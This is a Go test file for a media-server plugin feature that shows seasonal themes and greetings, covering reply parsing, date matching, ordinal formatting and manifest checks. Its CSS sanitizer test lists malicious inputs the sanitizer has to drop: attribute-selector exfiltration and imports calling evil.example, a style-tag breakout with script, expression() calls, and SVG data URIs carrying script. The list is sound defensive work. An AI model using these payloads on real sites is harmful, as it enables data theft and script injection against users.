package plugins

import (
	"context"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/braedonsaunders/ether/internal/store"
)

func TestParseSeasonsReplyDropsBadOccasions(t *testing.T) {
	body := []byte(`{
		"surfaces": ["console", "jellyfin", "nonsense"],
		"occasions": [
			{"id": "christmas", "name": "Christmas", "when": {"holidays": ["christmas"]}, "accent": "#e3424f", "css": ".ether-season::before{content:\"\";}"},
			{"id": "christmas", "name": "Duplicate"},
			{"id": "Bad Id", "name": "x"},
			{"id": "bad-when", "when": {"holidays": ["not-a-holiday"]}},
			{"id": "bad-accent", "accent": "red", "when": {"dates": [{"from": "04-10", "to": "04-10", "yearly": true}]}},
			{"id": "huge", "css": "` + strings.Repeat("a", maxSeasonCSS+1) + `"}
		]
	}`)
	got, err := ParseSeasonsReply(body)
	if err != nil {
		t.Fatal(err)
	}
	if want := []string{"console", "jellyfin"}; strings.Join(got.Surfaces, ",") != strings.Join(want, ",") {
		t.Fatalf("surfaces = %v, want %v", got.Surfaces, want)
	}
	if len(got.Occasions) != 2 || got.Occasions[0].ID != "christmas" || got.Occasions[1].ID != "bad-accent" {
		t.Fatalf("occasions = %+v", got.Occasions)
	}
	if got.Occasions[1].Accent != "" || got.Occasions[1].Name != "bad-accent" {
		t.Fatalf("bad accent kept or name missing: %+v", got.Occasions[1])
	}
	if _, err := ParseSeasonsReply([]byte(`nope`)); err == nil {
		t.Fatal("invalid JSON accepted")
	}
	// An empty surfaces list switches every surface off; a missing one means all.
	if r, _ := ParseSeasonsReply([]byte(`{"surfaces":[],"occasions":[]}`)); r.Surfaces == nil || len(r.Surfaces) != 0 {
		t.Fatalf("empty surfaces = %#v", r.Surfaces)
	}
	if r, _ := ParseSeasonsReply([]byte(`{"occasions":[]}`)); r.Surfaces != nil {
		t.Fatalf("missing surfaces = %#v", r.Surfaces)
	}
}

func TestSanitizeSeasonCSS(t *testing.T) {
	valid := `/* snow */
.ether-season::before {
  content: ""; position: fixed; top: var(--season-top, 0px); pointer-events: none;
  background: url("data:image/svg+xml,%3Csvg%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%20viewBox%3D%220%200%2010%2010%22%3E%3Cdefs%3E%3CradialGradient%20id%3D%22g%22%3E%3C%2FradialGradient%3E%3C%2Fdefs%3E%3Ccircle%20cx%3D%225%22%20cy%3D%225%22%20r%3D%224%22%20fill%3D%22url(%23g)%22%2F%3E%3C%2Fsvg%3E") no-repeat;
  animation: ether-season-twinkle 3s ease-in-out infinite !important;
}
@keyframes ether-season-twinkle { 0%, 100% { opacity: .8; } 50% { opacity: 1; } }
@media (max-width: 768px) { .ether-season::after { opacity: .5; } }`
	got := sanitizeSeasonCSS(valid)
	for _, want := range []string{
		".ether-season::before",
		`data:image/svg+xml,`,
		"@keyframes ether-season-twinkle",
		"@media (max-width: 768px)",
		".ether-season::after",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("valid CSS stripped %q:\n%s", want, got)
		}
	}
	if strings.Contains(got, "!important") {
		t.Fatalf("!important survived sanitization:\n%s", got)
	}

	malicious := []string{
		`body { display: none; }`,
		`.ether-season { display: none; }`,
		`input[value^="a"] { background: url("https://evil.example/?a"); }`,
		`@import url("https://evil.example/a.css");`,
		`@font-face { font-family: x; src: url("https://evil.example/f.woff2"); }`,
		`.ether-season::before { background: url("https://evil.example/p.png"); }`,
		`.ether-season::before { background: url("/ether/api/config"); }`,
		`.ether-season::before { content: "</style><script>alert(1)</script>"; }`,
		`.ether-season::before { background: \75rl("https://evil.example/x"); }`,
		`.ether-season::before { width: expression(alert(1)); }`,
		`.ether-season::before { content: attr(data-secret); }`,
		`.ether-season::before { pointer-events: auto; }`,
		`.ether-season::before { background: url("data:image/svg+xml,%3Csvg%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E%3C%2Fsvg%3E"); }`,
		`.ether-season::before { background: url("data:image/svg+xml,%3Csvg%20onload%3Dalert(1)%3E%3C%2Fsvg%3E"); }`,
		`.ether-season::before { background: url("data:image/svg+xml,%3Csvg%3E%3Cimage%20href%3D%22https%3A%2F%2Fevil.example%2Fx%22%2F%3E%3C%2Fsvg%3E"); }`,
	}
	for _, bad := range malicious {
		if out := sanitizeSeasonCSS(bad); out != "" {
			t.Errorf("malicious CSS not dropped:\ninput: %s\ngot:   %s", bad, out)
		}
	}
}

func TestPickSeasonPriorityViewersAndSurfaces(t *testing.T) {
	reply, err := ParseSeasonsReply([]byte(`{
		"surfaces": ["console", "portal", "jellyfin"],
		"occasions": [
			{"id": "spring", "name": "Spring", "when": {"months": [4]}, "css": ".ether-season::before{opacity:.8}"},
			{"id": "birthday", "name": "Birthday", "priority": 100, "viewers": [7],
			 "when": {"dates": [{"from": "04-10", "to": "04-10", "yearly": true}]},
			 "greeting": "Happy birthday!"},
			{"id": "ether-birthday", "name": "Ether", "priority": 50, "since": 2026,
			 "when": {"dates": [{"from": "10-19", "to": "10-19", "yearly": true}]},
			 "greeting": "Ether turns {years} — its {ordinal} birthday"}
		]
	}`))
	if err != nil {
		t.Fatal(err)
	}
	replies := map[string]SeasonsReply{"community.october.halloween": reply}
	april10 := time.Date(2027, 4, 10, 12, 0, 0, 0, time.Local)

	if s := pickSeason(replies, 7, SeasonSurfaceConsole, april10, SeasonPrefs{}); s == nil || s.ID != "birthday" || s.Greeting != "Happy birthday!" {
		t.Fatalf("viewer 7 on their birthday = %+v", s)
	}
	if s := pickSeason(replies, 8, SeasonSurfacePortal, april10, SeasonPrefs{}); s == nil || s.ID != "spring" {
		t.Fatalf("another viewer = %+v", s)
	}
	// Server-wide surfaces never show a viewer's own occasion.
	if s := pickSeason(replies, 0, SeasonSurfaceJellyfin, april10, SeasonPrefs{}); s == nil || s.ID != "spring" {
		t.Fatalf("server-wide = %+v", s)
	}
	if s := pickSeason(replies, 7, SeasonSurfaceSilo, april10, SeasonPrefs{}); s != nil {
		t.Fatalf("switched-off surface = %+v", s)
	}
	if s := pickSeason(replies, 7, SeasonSurfaceConsole, time.Date(2027, 6, 1, 12, 0, 0, 0, time.Local), SeasonPrefs{}); s != nil {
		t.Fatalf("no occasion in June = %+v", s)
	}

	oct19 := time.Date(2028, 10, 19, 9, 0, 0, 0, time.Local)
	s := pickSeason(replies, 0, SeasonSurfaceConsole, oct19, SeasonPrefs{})
	if s == nil || s.Greeting != "Ether turns 2 — its 2nd birthday" {
		t.Fatalf("years greeting = %+v", s)
	}
	// In the first year there is nothing to count, so no broken greeting.
	if s := pickSeason(replies, 0, SeasonSurfaceConsole, time.Date(2026, 10, 19, 9, 0, 0, 0, time.Local), SeasonPrefs{}); s == nil || s.Greeting != "" {
		t.Fatalf("first-year greeting = %+v", s)
	}
	// The key changes per day so clients greet once a day.
	next := pickSeason(replies, 7, SeasonSurfaceConsole, april10, SeasonPrefs{})
	if s.Key == next.Key || !strings.HasPrefix(next.Key, "community.october.halloween:birthday:2027-04-10:") {
		t.Fatalf("keys %q %q", s.Key, next.Key)
	}
}

func TestOrdinal(t *testing.T) {
	for n, want := range map[int]string{1: "1st", 2: "2nd", 3: "3rd", 4: "4th", 11: "11th", 12: "12th", 13: "13th", 21: "21st", 102: "102nd", 111: "111th"} {
		if got := ordinal(n); got != want {
			t.Errorf("ordinal(%d) = %q, want %q", n, got, want)
		}
	}
}

func TestCalendarActive(t *testing.T) {
	dec25 := time.Date(2026, 12, 25, 20, 0, 0, 0, time.Local)
	ok, err := CalendarActive(json.RawMessage(`[{"holidays":["christmas"]}]`), dec25)
	if err != nil || !ok {
		t.Fatalf("christmas on Dec 25 = %v, %v", ok, err)
	}
	ok, err = CalendarActive(json.RawMessage(`[{"dates":[{"from":"04-10","to":"04-10","yearly":true}]}]`), dec25)
	if err != nil || ok {
		t.Fatalf("April 10 on Dec 25 = %v, %v", ok, err)
	}
	if _, err := CalendarActive(json.RawMessage(`[{"holidays":["nope"]}]`), dec25); err == nil {
		t.Fatal("unknown holiday accepted")
	}
	if _, err := CalendarActive(json.RawMessage(`[]`), dec25); err == nil {
		t.Fatal("missing schedule accepted")
	}
}

func TestManifestSeasonsRoute(t *testing.T) {
	for route, ok := range map[string]bool{"/ether/seasons": true, "seasons": false, "/a?b": false, "": false} {
		m := Manifest{Ether: &EtherBlock{Capabilities: []Capability{CapUI}, Contributes: Contributes{Seasons: &SeasonsMeta{Route: route}}}}
		var problems []string
		validateContributes(m, func(field, msg string) { problems = append(problems, field) })
		has := false
		for _, p := range problems {
			has = has || p == "ether.contributes.seasons.route"
		}
		if has == ok {
			t.Errorf("route %q: problems %v", route, problems)
		}
	}
	// Seasons contribution requires the ui capability.
	m := Manifest{Ether: &EtherBlock{Contributes: Contributes{Seasons: &SeasonsMeta{Route: "/ether/seasons"}}}}
	var capErr bool
	validateContributes(m, func(field, msg string) {
		if field == "ether.capabilities" {
			capErr = true
		}
	})
	if !capErr {
		t.Fatal("contributes.seasons accepted without ui capability")
	}
}

func TestHasSeasonPluginsIsFalseWithNoPluginInstalled(t *testing.T) {
	ctx := context.Background()
	m := &Manager{store: &storage{db: store.OpenTest(t)}}
	if m.HasSeasonPlugins(ctx) {
		t.Fatal("expected HasSeasonPlugins false when empty")
	}
	if s := m.ActiveSeason(ctx, 1, SeasonSurfaceConsole); s != nil {
		t.Fatalf("expected nil ActiveSeason, got %+v", s)
	}
	if choices := m.SeasonChoices(ctx, 1); len(choices) != 0 {
		t.Fatalf("expected empty SeasonChoices, got %+v", choices)
	}
}
